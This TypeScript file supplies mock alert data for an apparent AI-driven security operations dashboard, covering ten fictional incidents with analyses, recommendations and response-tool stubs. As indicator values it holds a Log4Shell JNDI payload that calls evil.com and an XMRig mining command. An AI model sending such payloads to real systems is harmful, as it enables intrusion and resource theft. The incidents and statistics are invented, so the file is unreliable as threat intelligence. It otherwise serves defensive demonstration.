export type Severity = 'critical' | 'high' | 'medium' | 'low';
export type AlertStatus = 'open' | 'investigating' | 'resolved' | 'dismissed';

export interface Alert {
  id: string;
  title: string;
  description: string;
  severity: Severity;
  status: AlertStatus;
  source: string;
  sourceIP: string;
  destinationIP: string;
  timestamp: string;
  category: string;
  mitreTactic: string;
  mitreId: string;
  affectedAssets: string[];
  iocType: string;
  iocValue: string;
  aiSolution: AISolution;
  mcpTools: MCPTool[];
  _raw?: unknown;
  ai_model?: AiModelOutput;
}

export interface AISolution {
  summary: string;
  riskScore: number;
  confidence: number;
  analysis: string;
  recommendation: string[];
  automatedActions: string[];
  relatedCVEs: string[];
  threatIntelligence: string;
}

export interface MCPTool {
  id: string;
  name: string;
  description: string;
  category: string;
  status: 'ready' | 'running' | 'completed' | 'failed';
  icon: string;
}

export type AiModelOutput = {
  summary: string;
  severity: 'low' | 'medium' | 'high' | 'critical';
  category: string;
  indicators: string[];
  impact: string;
  recommended_actions: string[];
};

export const mockAlerts: Alert[] = [
  {
    id: 'ALT-001',
    title: 'Ransomware Encryption Activity Detected',
    description: 'Multiple file encryption events detected on endpoint WORKSTATION-0147. Rapid file modification pattern consistent with ransomware behavior. Over 2,400 files modified in the last 3 minutes with entropy changes suggesting encryption.',
    severity: 'critical',
    status: 'open',
    source: 'EDR - CrowdStrike Falcon',
    sourceIP: '10.0.15.47',
    destinationIP: 'N/A',
    timestamp: '2024-12-15T14:23:00Z',
    category: 'Malware',
    mitreTactic: 'Impact',
    mitreId: 'T1486',
    affectedAssets: ['WORKSTATION-0147', 'FILE-SERVER-03', 'BACKUP-NAS-01'],
    iocType: 'File Hash',
    iocValue: 'a3b2c1d4e5f6789012345678abcdef90',
    aiSolution: {
      summary: 'Active ransomware infection detected with LockBit 3.0 characteristics. Immediate isolation required to prevent lateral movement.',
      riskScore: 98,
      confidence: 96,
      analysis: 'The file modification pattern, encryption signatures, and process behavior tree strongly correlate with LockBit 3.0 ransomware variant. The malware appears to have entered via a phishing email attachment (macro-enabled document) and has been dormant for approximately 72 hours before activation. Lateral movement via SMB has been attempted to FILE-SERVER-03.',
      recommendation: [
        'Immediately isolate WORKSTATION-0147 from the network',
        'Block the identified C2 IP addresses at the firewall level',
        'Initiate forensic image capture of affected endpoints',
        'Check backup integrity on BACKUP-NAS-01',
        'Reset credentials for the affected user account',
        'Deploy updated YARA rules across all endpoints',
        'Notify incident response team and escalate to P1'
      ],
      automatedActions: [
        'Network isolation initiated for WORKSTATION-0147',
        'C2 domains added to DNS blackhole',
        'User account temporarily disabled',
        'Backup verification scan triggered'
      ],
      relatedCVEs: ['CVE-2023-44487', 'CVE-2023-36884'],
      threatIntelligence: 'LockBit 3.0 has been actively targeting manufacturing and healthcare sectors. Recent campaigns use double extortion techniques. Known C2 infrastructure overlaps with previously identified APT campaigns.'
    },
    mcpTools: [
      { id: 'mcp-1', name: 'Network Isolator', description: 'Isolate compromised endpoints from network', category: 'Containment', status: 'ready', icon: 'shield' },
      { id: 'mcp-2', name: 'Forensic Collector', description: 'Collect forensic artifacts and memory dumps', category: 'Investigation', status: 'ready', icon: 'search' },
      { id: 'mcp-3', name: 'IOC Scanner', description: 'Scan all endpoints for related IOCs', category: 'Detection', status: 'ready', icon: 'scan' },
      { id: 'mcp-4', name: 'Backup Validator', description: 'Validate backup integrity and availability', category: 'Recovery', status: 'ready', icon: 'database' },
      { id: 'mcp-5', name: 'Threat Intel Enricher', description: 'Enrich IOCs with threat intelligence feeds', category: 'Intelligence', status: 'ready', icon: 'globe' },
      { id: 'mcp-6', name: 'YARA Deployer', description: 'Deploy updated YARA rules to all endpoints', category: 'Detection', status: 'ready', icon: 'code' }
    ]
  },
  {
    id: 'ALT-002',
    title: 'Brute Force Attack on SSH Service',
    description: 'Over 15,000 failed SSH login attempts detected from external IP 185.220.101.34 targeting production server PROD-WEB-01. Attack pattern suggests credential stuffing using known leaked password databases.',
    severity: 'high',
    status: 'investigating',
    source: 'SIEM - Splunk',
    sourceIP: '185.220.101.34',
    destinationIP: '10.0.1.25',
    timestamp: '2024-12-15T13:45:00Z',
    category: 'Credential Access',
    mitreTactic: 'Credential Access',
    mitreId: 'T1110.004',
    affectedAssets: ['PROD-WEB-01', 'PROD-WEB-02'],
    iocType: 'IP Address',
    iocValue: '185.220.101.34',
    aiSolution: {
      summary: 'Distributed brute force attack originating from known Tor exit node. Attack is part of a larger credential stuffing campaign.',
      riskScore: 78,
      confidence: 92,
      analysis: 'The attacking IP is a known Tor exit node associated with multiple previous brute force campaigns. The login attempts use a combination of common usernames and passwords from the RockYou2024 breach compilation. While no successful authentication has been detected, the attack volume is increasing and may indicate reconnaissance for a larger campaign.',
      recommendation: [
        'Block source IP at perimeter firewall immediately',
        'Implement rate limiting on SSH service',
        'Enable multi-factor authentication for all SSH access',
        'Review and rotate SSH keys on affected servers',
        'Deploy fail2ban or equivalent on target servers',
        'Audit all successful logins in the past 24 hours'
      ],
      automatedActions: [
        'IP address added to firewall blocklist',
        'Rate limiting rule applied to SSH service',
        'Alert escalated to SOC Tier 2'
      ],
      relatedCVEs: [],
      threatIntelligence: 'IP 185.220.101.34 is a Tor exit node with a reputation score of 2/100. It has been associated with 47 separate attack campaigns in the last 30 days across multiple organizations.'
    },
    mcpTools: [
      { id: 'mcp-7', name: 'IP Blocker', description: 'Block malicious IPs at firewall level', category: 'Containment', status: 'ready', icon: 'ban' },
      { id: 'mcp-8', name: 'Log Analyzer', description: 'Deep analysis of authentication logs', category: 'Investigation', status: 'ready', icon: 'file-text' },
      { id: 'mcp-9', name: 'Credential Auditor', description: 'Audit compromised credentials against breach databases', category: 'Assessment', status: 'ready', icon: 'key' },
      { id: 'mcp-10', name: 'GeoIP Tracker', description: 'Track and visualize attack origin geolocation', category: 'Intelligence', status: 'ready', icon: 'map-pin' }
    ]
  },
  {
    id: 'ALT-003',
    title: 'Data Exfiltration via DNS Tunneling',
    description: 'Anomalous DNS query patterns detected from internal host 10.0.8.112. High volume of TXT record queries with encoded payloads to suspicious domain suggesting data exfiltration via DNS tunneling.',
    severity: 'critical',
    status: 'open',
    source: 'NDR - Darktrace',
    sourceIP: '10.0.8.112',
    destinationIP: '45.33.32.156',
    timestamp: '2024-12-15T12:15:00Z',
    category: 'Exfiltration',
    mitreTactic: 'Exfiltration',
    mitreId: 'T1048.003',
    affectedAssets: ['DB-SERVER-02', 'INT-PROXY-01'],
    iocType: 'Domain',
    iocValue: 'update-service.dynamicdns.cc',
    aiSolution: {
      summary: 'Active data exfiltration detected using DNS tunneling technique. Estimated 450MB of data has been exfiltrated over the past 6 hours.',
      riskScore: 95,
      confidence: 89,
      analysis: 'DNS query analysis reveals base64-encoded data segments being transmitted via TXT record queries to the domain update-service.dynamicdns.cc. The domain was registered 3 days ago and resolves to infrastructure in a jurisdiction known for hosting threat actor operations. The exfiltrated data volume and pattern suggest database records are being systematically extracted.',
      recommendation: [
        'Block the malicious domain at DNS resolver level immediately',
        'Isolate the compromised host from the network',
        'Analyze DNS query logs to determine data exfiltration volume',
        'Identify what data was accessed on DB-SERVER-02',
        'Implement DNS query logging and monitoring',
        'Deploy DNS security solution (DNSSEC/DoH filtering)',
        'Notify data protection officer if PII involved'
      ],
      automatedActions: [
        'Malicious domain blocked at DNS resolver',
        'Network traffic capture initiated for forensic analysis',
        'Database access audit triggered on DB-SERVER-02'
      ],
      relatedCVEs: ['CVE-2024-1071'],
      threatIntelligence: 'DNS tunneling is increasingly used by APT groups including APT29 and Lazarus Group. The infrastructure pattern matches previously identified campaigns targeting financial sector organizations.'
    },
    mcpTools: [
      { id: 'mcp-11', name: 'DNS Sinkhole', description: 'Redirect malicious DNS queries to sinkhole', category: 'Containment', status: 'ready', icon: 'shield-off' },
      { id: 'mcp-12', name: 'Traffic Decoder', description: 'Decode and analyze DNS tunnel payloads', category: 'Investigation', status: 'ready', icon: 'binary' },
      { id: 'mcp-13', name: 'Data Loss Assessor', description: 'Assess potential data loss and identify exfiltrated content', category: 'Assessment', status: 'ready', icon: 'alert-triangle' },
      { id: 'mcp-14', name: 'Network Flow Analyzer', description: 'Analyze network flow data for additional tunnels', category: 'Detection', status: 'ready', icon: 'activity' },
      { id: 'mcp-15', name: 'WHOIS Investigator', description: 'Investigate domain registration and infrastructure', category: 'Intelligence', status: 'ready', icon: 'search' }
    ]
  },
  {
    id: 'ALT-004',
    title: 'Privilege Escalation - Unauthorized Admin Access',
    description: 'Standard user account jsmith@corp.local elevated to domain administrator privileges without change management approval. Activity detected outside business hours from VPN connection.',
    severity: 'high',
    status: 'open',
    source: 'IAM - Microsoft Entra ID',
    sourceIP: '192.168.50.22',
    destinationIP: '10.0.0.5',
    timestamp: '2024-12-15T03:22:00Z',
    category: 'Privilege Escalation',
    mitreTactic: 'Privilege Escalation',
    mitreId: 'T1078.002',
    affectedAssets: ['DC-PRIMARY-01', 'AD-FOREST'],
    iocType: 'User Account',
    iocValue: 'jsmith@corp.local',
    aiSolution: {
      summary: 'Unauthorized privilege escalation detected. The user account may be compromised and used for domain takeover attempt.',
      riskScore: 88,
      confidence: 85,
      analysis: 'The account jsmith@corp.local was elevated to Domain Admin at 03:22 UTC, well outside the users normal working hours (09:00-18:00 UTC). The elevation was performed from a VPN session originating from an unusual geographic location (Eastern Europe). No change management ticket exists for this modification. The account has accessed 14 sensitive group policies since elevation.',
      recommendation: [
        'Immediately revoke Domain Admin privileges from the account',
        'Force password reset and revoke all active sessions',
        'Review all actions performed with elevated privileges',
        'Enable conditional access policies for admin operations',
        'Implement PIM (Privileged Identity Management) for admin roles',
        'Check for persistence mechanisms (scheduled tasks, services)'
      ],
      automatedActions: [
        'Account flagged for immediate review',
        'Active sessions inventory compiled',
        'Group policy change audit initiated'
      ],
      relatedCVEs: ['CVE-2024-26209', 'CVE-2023-23397'],
      threatIntelligence: 'Compromised VPN credentials are a primary initial access vector for ransomware groups. The geographic anomaly pattern is consistent with credential marketplace purchases.'
    },
    mcpTools: [
      { id: 'mcp-16', name: 'Privilege Revoker', description: 'Revoke elevated privileges and reset permissions', category: 'Containment', status: 'ready', icon: 'user-x' },
      { id: 'mcp-17', name: 'Session Terminator', description: 'Force terminate all active user sessions', category: 'Containment', status: 'ready', icon: 'log-out' },
      { id: 'mcp-18', name: 'AD Audit Trail', description: 'Full audit trail of Active Directory modifications', category: 'Investigation', status: 'ready', icon: 'clipboard-list' },
      { id: 'mcp-19', name: 'Persistence Hunter', description: 'Scan for persistence mechanisms in AD', category: 'Detection', status: 'ready', icon: 'crosshair' }
    ]
  },
  {
    id: 'ALT-005',
    title: 'Suspicious PowerShell Execution Chain',
    description: 'Obfuscated PowerShell script execution detected with encoded commands. Script attempts to download secondary payload from external server and disable Windows Defender.',
    severity: 'high',
    status: 'investigating',
    source: 'EDR - Microsoft Defender',
    sourceIP: '10.0.12.88',
    destinationIP: '91.215.85.142',
    timestamp: '2024-12-15T10:05:00Z',
    category: 'Execution',
    mitreTactic: 'Execution',
    mitreId: 'T1059.001',
    affectedAssets: ['WORKSTATION-0312'],
    iocType: 'URL',
    iocValue: 'hxxps://cdn-update[.]serveirc[.]com/payload.ps1',
    aiSolution: {
      summary: 'Multi-stage PowerShell attack chain detected. Initial dropper is attempting to establish persistence and download Cobalt Strike beacon.',
      riskScore: 82,
      confidence: 91,
      analysis: 'The PowerShell execution chain uses multiple layers of obfuscation including Base64 encoding, string concatenation, and environment variable substitution. The decoded payload attempts to: 1) Disable AMSI, 2) Download a secondary payload from a known malicious infrastructure, 3) Create a scheduled task for persistence, 4) Inject into a legitimate process (explorer.exe).',
      recommendation: [
        'Isolate the affected workstation immediately',
        'Block the C2 domain and IP at all network boundaries',
        'Collect PowerShell script block logs for analysis',
        'Check for scheduled task persistence mechanisms',
        'Scan for Cobalt Strike beacons across the network',
        'Review email gateway for the initial delivery vector'
      ],
      automatedActions: [
        'PowerShell constrained language mode enforced',
        'Malicious URL blocked at proxy',
        'Process tree captured for analysis'
      ],
      relatedCVEs: ['CVE-2024-38112'],
      threatIntelligence: 'The C2 infrastructure matches known Cobalt Strike team servers used by FIN7 threat group. Similar TTPs have been observed in recent campaigns targeting retail and hospitality sectors.'
    },
    mcpTools: [
      { id: 'mcp-20', name: 'Script Deobfuscator', description: 'Automatically deobfuscate PowerShell scripts', category: 'Investigation', status: 'ready', icon: 'code' },
      { id: 'mcp-21', name: 'Process Tree Analyzer', description: 'Analyze full process execution tree', category: 'Investigation', status: 'ready', icon: 'git-branch' },
      { id: 'mcp-22', name: 'C2 Beacon Scanner', description: 'Scan network for Cobalt Strike beacons', category: 'Detection', status: 'ready', icon: 'radio' },
      { id: 'mcp-23', name: 'Endpoint Quarantine', description: 'Full endpoint quarantine with evidence preservation', category: 'Containment', status: 'ready', icon: 'lock' }
    ]
  },
  {
    id: 'ALT-006',
    title: 'Phishing Campaign - Credential Harvesting',
    description: 'Multiple users reported receiving sophisticated phishing emails impersonating IT department. Landing page harvests O365 credentials with real-time MFA bypass capability.',
    severity: 'medium',
    status: 'investigating',
    source: 'Email Security - Proofpoint',
    sourceIP: '203.0.113.45',
    destinationIP: 'N/A',
    timestamp: '2024-12-15T09:30:00Z',
    category: 'Initial Access',
    mitreTactic: 'Initial Access',
    mitreId: 'T1566.002',
    affectedAssets: ['EMAIL-GW-01', 'O365-TENANT'],
    iocType: 'URL',
    iocValue: 'hxxps://microsoft365-auth[.]security-update[.]net',
    aiSolution: {
      summary: 'Evilginx2-based phishing campaign targeting O365 credentials with real-time session hijacking capability. 3 users have potentially submitted credentials.',
      riskScore: 72,
      confidence: 94,
      analysis: 'The phishing infrastructure uses Evilginx2 reverse proxy to perform real-time MFA interception. The phishing domain was registered 24 hours ago with a valid SSL certificate from Lets Encrypt. Email analysis shows the campaign targeted 156 users with personalized lures referencing actual internal projects. Three users clicked the link and potentially submitted credentials.',
      recommendation: [
        'Block the phishing domain across all security controls',
        'Reset passwords for users who clicked the link',
        'Revoke all active O365 sessions for affected users',
        'Implement FIDO2 keys for high-risk users',
        'Deploy additional email filtering rules',
        'Send organization-wide phishing awareness notification'
      ],
      automatedActions: [
        'Phishing URL blocked at proxy and email gateway',
        'Affected user accounts flagged for review',
        'Similar email patterns quarantined from mailboxes'
      ],
      relatedCVEs: [],
      threatIntelligence: 'Evilginx2-based campaigns have seen a 340% increase in Q4 2024. This infrastructure pattern matches the Storm-1575 threat cluster known for BEC operations.'
    },
    mcpTools: [
      { id: 'mcp-24', name: 'Email Purger', description: 'Search and purge phishing emails from all mailboxes', category: 'Containment', status: 'ready', icon: 'trash-2' },
      { id: 'mcp-25', name: 'Credential Reset', description: 'Mass credential reset for affected users', category: 'Remediation', status: 'ready', icon: 'refresh-cw' },
      { id: 'mcp-26', name: 'Phish Analyzer', description: 'Deep analysis of phishing infrastructure', category: 'Investigation', status: 'ready', icon: 'mail' },
      { id: 'mcp-27', name: 'URL Reputation Check', description: 'Check URL against multiple reputation services', category: 'Intelligence', status: 'ready', icon: 'link' }
    ]
  },
  {
    id: 'ALT-007',
    title: 'Cryptomining Activity on Cloud Instance',
    description: 'Unusual CPU utilization pattern (sustained 98%) detected on AWS EC2 instance i-0abc123def456. XMRig cryptocurrency miner process identified running under compromised service account.',
    severity: 'medium',
    status: 'open',
    source: 'CSPM - Wiz',
    sourceIP: '10.0.200.15',
    destinationIP: '142.250.80.46',
    timestamp: '2024-12-15T08:10:00Z',
    category: 'Resource Hijacking',
    mitreTactic: 'Impact',
    mitreId: 'T1496',
    affectedAssets: ['AWS-EC2-i-0abc123def456', 'AWS-IAM-svc-app01'],
    iocType: 'Process',
    iocValue: 'xmrig --coin monero --pool pool.minexmr.com',
    aiSolution: {
      summary: 'Cryptomining malware deployed via compromised IAM credentials. The service account key was exposed in a public GitHub repository.',
      riskScore: 65,
      confidence: 97,
      analysis: 'Investigation reveals the service account credentials were committed to a public GitHub repository 48 hours ago. The attacker used these credentials to deploy an XMRig Monero miner on the EC2 instance. The mining pool connection is to pool.minexmr.com. Estimated unauthorized compute cost: $2,400/day. No lateral movement detected, attack appears to be purely financially motivated.',
      recommendation: [
        'Terminate the mining process and quarantine the instance',
        'Rotate all credentials for the compromised service account',
        'Scan GitHub for any additional exposed credentials',
        'Implement AWS Secrets Manager for credential management',
        'Enable GuardDuty CryptoCurrency detection',
        'Review IAM policies and implement least privilege'
      ],
      automatedActions: [
        'Mining process terminated',
        'Instance security group restricted',
        'CloudTrail audit log analysis initiated'
      ],
      relatedCVEs: [],
      threatIntelligence: 'Cryptojacking remains one of the most common cloud security incidents. Automated scanning of GitHub for exposed cloud credentials is performed by multiple threat actor groups within minutes of commits.'
    },
    mcpTools: [
      { id: 'mcp-28', name: 'Cloud Instance Manager', description: 'Manage and remediate cloud instances', category: 'Containment', status: 'ready', icon: 'cloud' },
      { id: 'mcp-29', name: 'Secret Scanner', description: 'Scan code repositories for exposed secrets', category: 'Detection', status: 'ready', icon: 'eye' },
      { id: 'mcp-30', name: 'IAM Analyzer', description: 'Analyze and remediate IAM permissions', category: 'Assessment', status: 'ready', icon: 'users' },
      { id: 'mcp-31', name: 'Cost Impact Calculator', description: 'Calculate financial impact of resource hijacking', category: 'Assessment', status: 'ready', icon: 'dollar-sign' }
    ]
  },
  {
    id: 'ALT-008',
    title: 'Lateral Movement via PsExec Detected',
    description: 'PsExec remote execution tool detected being used to move laterally across multiple internal systems. Activity originates from previously compromised workstation in the marketing department.',
    severity: 'critical',
    status: 'open',
    source: 'EDR - SentinelOne',
    sourceIP: '10.0.5.33',
    destinationIP: '10.0.5.40-55',
    timestamp: '2024-12-15T11:45:00Z',
    category: 'Lateral Movement',
    mitreTactic: 'Lateral Movement',
    mitreId: 'T1570',
    affectedAssets: ['WORKSTATION-MKT-05', 'WORKSTATION-MKT-06', 'WORKSTATION-MKT-07', 'PRINT-SERVER-02'],
    iocType: 'Tool',
    iocValue: 'PsExec.exe (renamed as svchost_update.exe)',
    aiSolution: {
      summary: 'Active lateral movement campaign using renamed PsExec binary. Attacker has compromised 4 systems and is attempting to reach the print server for potential privilege escalation.',
      riskScore: 92,
      confidence: 88,
      analysis: 'The attacker is using a renamed PsExec binary (svchost_update.exe) to move laterally through the marketing VLAN. The initial compromise vector appears to be a watering hole attack from a compromised industry news website visited 5 days ago. The attacker is systematically accessing each workstation, dumping credentials, and moving to the next target. Targeting the print server suggests an attempt to exploit PrintNightmare variants for SYSTEM-level access.',
      recommendation: [
        'Isolate the entire marketing VLAN immediately',
        'Block PsExec execution via application control policies',
        'Credential dump analysis on all affected systems',
        'Patch print spooler service on all servers',
        'Deploy network microsegmentation',
        'Implement LAPS for local administrator passwords',
        'Full malware scan on all affected endpoints'
      ],
      automatedActions: [
        'VLAN isolation rules applied',
        'PsExec hash blocked across all endpoints',
        'Network segmentation rules updated',
        'Credential exposure assessment triggered'
      ],
      relatedCVEs: ['CVE-2021-34527', 'CVE-2021-1675'],
      threatIntelligence: 'PsExec-based lateral movement remains a top TTP used by ransomware operators. The renamed binary technique is commonly employed by BlackCat/ALPHV affiliates during pre-encryption reconnaissance phases.'
    },
    mcpTools: [
      { id: 'mcp-32', name: 'VLAN Isolator', description: 'Network segment isolation for containment', category: 'Containment', status: 'ready', icon: 'wifi-off' },
      { id: 'mcp-33', name: 'Credential Dumper Detector', description: 'Detect and analyze credential dumping tools', category: 'Detection', status: 'ready', icon: 'unlock' },
      { id: 'mcp-34', name: 'App Control Enforcer', description: 'Deploy application control policies', category: 'Prevention', status: 'ready', icon: 'shield-check' },
      { id: 'mcp-35', name: 'Lateral Movement Mapper', description: 'Map all lateral movement paths in the network', category: 'Investigation', status: 'ready', icon: 'git-merge' },
      { id: 'mcp-36', name: 'Patch Deployer', description: 'Emergency patch deployment to vulnerable systems', category: 'Remediation', status: 'ready', icon: 'download' }
    ]
  },
  {
    id: 'ALT-009',
    title: 'SQL Injection Attack on Web Application',
    description: 'Automated SQL injection attack detected targeting the customer portal login page. Attack payloads include UNION-based and time-based blind injection techniques.',
    severity: 'medium',
    status: 'resolved',
    source: 'WAF - Cloudflare',
    sourceIP: '103.235.46.39',
    destinationIP: '10.0.1.50',
    timestamp: '2024-12-15T07:00:00Z',
    category: 'Web Attack',
    mitreTactic: 'Initial Access',
    mitreId: 'T1190',
    affectedAssets: ['WEB-APP-PORTAL', 'DB-CUSTOMER-01'],
    iocType: 'IP Address',
    iocValue: '103.235.46.39',
    aiSolution: {
      summary: 'Automated SQLMap-based attack blocked by WAF. No data exposure confirmed but application vulnerability requires immediate patching.',
      riskScore: 55,
      confidence: 95,
      analysis: 'WAF logs indicate the attacker used SQLMap with the --risk=3 --level=5 flags, attempting over 2,800 injection payloads. The attack targeted the username and password fields of the login page. While the WAF blocked all malicious requests, analysis reveals the underlying application is vulnerable to time-based blind SQL injection in the password field due to unsanitized input.',
      recommendation: [
        'Deploy parameterized queries for all database interactions',
        'Implement input validation and output encoding',
        'Review and update WAF rules for SQL injection patterns',
        'Perform full application security assessment',
        'Enable database activity monitoring',
        'Consider implementing a RASP solution'
      ],
      automatedActions: [
        'Attacking IP blocked at WAF',
        'Virtual patching rule deployed',
        'Application team notified via Jira ticket'
      ],
      relatedCVEs: ['CVE-2024-22120'],
      threatIntelligence: 'The source IP belongs to a known botnet infrastructure used for automated web application scanning. It has been observed targeting multiple organizations with SQLMap-based attacks.'
    },
    mcpTools: [
      { id: 'mcp-37', name: 'WAF Rule Manager', description: 'Deploy and manage WAF rules', category: 'Prevention', status: 'ready', icon: 'shield' },
      { id: 'mcp-38', name: 'Vulnerability Scanner', description: 'Scan web applications for SQL injection vulnerabilities', category: 'Assessment', status: 'ready', icon: 'search' },
      { id: 'mcp-39', name: 'DB Audit Logger', description: 'Enable enhanced database audit logging', category: 'Detection', status: 'ready', icon: 'database' }
    ]
  },
  {
    id: 'ALT-010',
    title: 'Zero-Day Exploit Attempt - Log4Shell Variant',
    description: 'New Log4j exploitation variant detected in HTTP headers targeting internal Java applications. The payload uses novel obfuscation to bypass existing detection rules.',
    severity: 'critical',
    status: 'open',
    source: 'IDS - Suricata',
    sourceIP: '198.51.100.23',
    destinationIP: '10.0.3.15',
    timestamp: '2024-12-15T14:50:00Z',
    category: 'Exploitation',
    mitreTactic: 'Initial Access',
    mitreId: 'T1190',
    affectedAssets: ['APP-SERVER-JAVA-01', 'APP-SERVER-JAVA-02', 'API-GATEWAY'],
    iocType: 'Payload',
    iocValue: '${${lower:j}ndi:${lower:l}dap://evil.com/x}',
    aiSolution: {
      summary: 'Novel Log4Shell exploitation variant using Unicode and nested resolution bypass techniques. Immediate patching and virtual patching required.',
      riskScore: 97,
      confidence: 93,
      analysis: 'A new variant of the Log4Shell (CVE-2021-44228) exploit has been detected using advanced obfuscation techniques including Unicode character substitution, nested lookups, and HTTP header injection across User-Agent, X-Forwarded-For, and custom headers. Three Java application servers are running vulnerable Log4j versions (2.14.1). The LDAP callback server is hosted on infrastructure associated with a Chinese APT group.',
      recommendation: [
        'Immediately update Log4j to version 2.17.1 or later on all servers',
        'Deploy virtual patching rules at WAF/IPS level',
        'Block outbound LDAP/RMI connections from application servers',
        'Implement network egress filtering',
        'Scan all Java applications for Log4j dependency usage',
        'Enable JVM flags to disable JNDI lookups as interim measure',
        'Review all HTTP access logs for exploitation attempts'
      ],
      automatedActions: [
        'Outbound LDAP blocked at firewall',
        'Virtual patching rules deployed',
        'Vulnerable server inventory compiled',
        'JVM mitigation flags applied'
      ],
      relatedCVEs: ['CVE-2021-44228', 'CVE-2021-45046', 'CVE-2021-45105', 'CVE-2021-44832'],
      threatIntelligence: 'Log4Shell continues to be one of the most exploited vulnerabilities globally. New obfuscation variants emerge regularly to bypass detection signatures. The callback infrastructure matches known APT41 operations targeting technology and government sectors.'
    },
    mcpTools: [
      { id: 'mcp-40', name: 'Dependency Scanner', description: 'Scan all applications for vulnerable Log4j versions', category: 'Assessment', status: 'ready', icon: 'package' },
      { id: 'mcp-41', name: 'Virtual Patch Manager', description: 'Deploy virtual patches for Log4Shell variants', category: 'Prevention', status: 'ready', icon: 'shield' },
      { id: 'mcp-42', name: 'Egress Filter', description: 'Configure network egress filtering rules', category: 'Containment', status: 'ready', icon: 'filter' },
      { id: 'mcp-43', name: 'JNDI Lookup Disabler', description: 'Disable JNDI lookups across all Java applications', category: 'Remediation', status: 'ready', icon: 'x-circle' },
      { id: 'mcp-44', name: 'Exploit Payload Decoder', description: 'Decode and analyze exploit payloads', category: 'Investigation', status: 'ready', icon: 'terminal' }
    ]
  }
];

export const globalStats = {
  totalAlerts: 1247,
  criticalAlerts: 42,
  highAlerts: 156,
  mediumAlerts: 489,
  lowAlerts: 560,
  resolvedToday: 87,
  avgResponseTime: '4.2 min',
  aiAccuracy: 94.7,
  threatsBlocked: 15823,
  activeIncidents: 12,
  endpointsMonitored: 3456,
  dataProcessedGB: 847,
  alertTrend: [
    { time: '00:00', critical: 2, high: 8, medium: 15, low: 22 },
    { time: '02:00', critical: 1, high: 5, medium: 12, low: 18 },
    { time: '04:00', critical: 0, high: 3, medium: 8, low: 14 },
    { time: '06:00', critical: 1, high: 6, medium: 18, low: 25 },
    { time: '08:00', critical: 3, high: 12, medium: 28, low: 35 },
    { time: '10:00', critical: 5, high: 18, medium: 35, low: 42 },
    { time: '12:00', critical: 4, high: 15, medium: 32, low: 38 },
    { time: '14:00', critical: 7, high: 22, medium: 40, low: 45 },
    { time: '16:00', critical: 6, high: 19, medium: 36, low: 40 },
    { time: '18:00', critical: 3, high: 14, medium: 28, low: 32 },
    { time: '20:00', critical: 2, high: 10, medium: 22, low: 28 },
    { time: '22:00', critical: 1, high: 7, medium: 16, low: 20 },
  ],
  attackCategories: [
    { name: 'Malware', value: 312, color: '#ef4444' },
    { name: 'Phishing', value: 278, color: '#f97316' },
    { name: 'Brute Force', value: 198, color: '#eab308' },
    { name: 'Data Exfil', value: 145, color: '#8b5cf6' },
    { name: 'Web Attack', value: 167, color: '#3b82f6' },
    { name: 'Insider Threat', value: 89, color: '#06b6d4' },
    { name: 'Other', value: 58, color: '#6b7280' },
  ],
  severityDistribution: [
    { name: 'Critical', value: 42, color: '#ef4444' },
    { name: 'High', value: 156, color: '#f97316' },
    { name: 'Medium', value: 489, color: '#eab308' },
    { name: 'Low', value: 560, color: '#22c55e' },
  ],
  topAttackedAssets: [
    { name: 'PROD-WEB-01', attacks: 145, risk: 92 },
    { name: 'DB-CUSTOMER-01', attacks: 98, risk: 88 },
    { name: 'EMAIL-GW-01', attacks: 87, risk: 75 },
    { name: 'API-GATEWAY', attacks: 76, risk: 82 },
    { name: 'DC-PRIMARY-01', attacks: 65, risk: 95 },
  ],
  geoAttacks: [
    { country: 'China', attacks: 3421, percentage: 28 },
    { country: 'Russia', attacks: 2156, percentage: 18 },
    { country: 'United States', attacks: 1897, percentage: 15 },
    { country: 'North Korea', attacks: 1234, percentage: 10 },
    { country: 'Iran', attacks: 987, percentage: 8 },
    { country: 'Brazil', attacks: 756, percentage: 6 },
    { country: 'Others', attacks: 1872, percentage: 15 },
  ],
  weeklyTrend: [
    { day: 'Mon', alerts: 178, resolved: 165 },
    { day: 'Tue', alerts: 195, resolved: 180 },
    { day: 'Wed', alerts: 210, resolved: 198 },
    { day: 'Thu', alerts: 188, resolved: 175 },
    { day: 'Fri', alerts: 165, resolved: 152 },
    { day: 'Sat', alerts: 142, resolved: 135 },
    { day: 'Sun', alerts: 130, resolved: 125 },
  ],
  mitreCoverage: [
    { tactic: 'Initial Access', coverage: 92 },
    { tactic: 'Execution', coverage: 88 },
    { tactic: 'Persistence', coverage: 85 },
    { tactic: 'Privilege Escalation', coverage: 90 },
    { tactic: 'Defense Evasion', coverage: 78 },
    { tactic: 'Credential Access', coverage: 87 },
    { tactic: 'Discovery', coverage: 82 },
    { tactic: 'Lateral Movement', coverage: 86 },
    { tactic: 'Collection', coverage: 75 },
    { tactic: 'Exfiltration', coverage: 80 },
    { tactic: 'Impact', coverage: 91 },
    { tactic: 'C2', coverage: 84 },
  ]
};
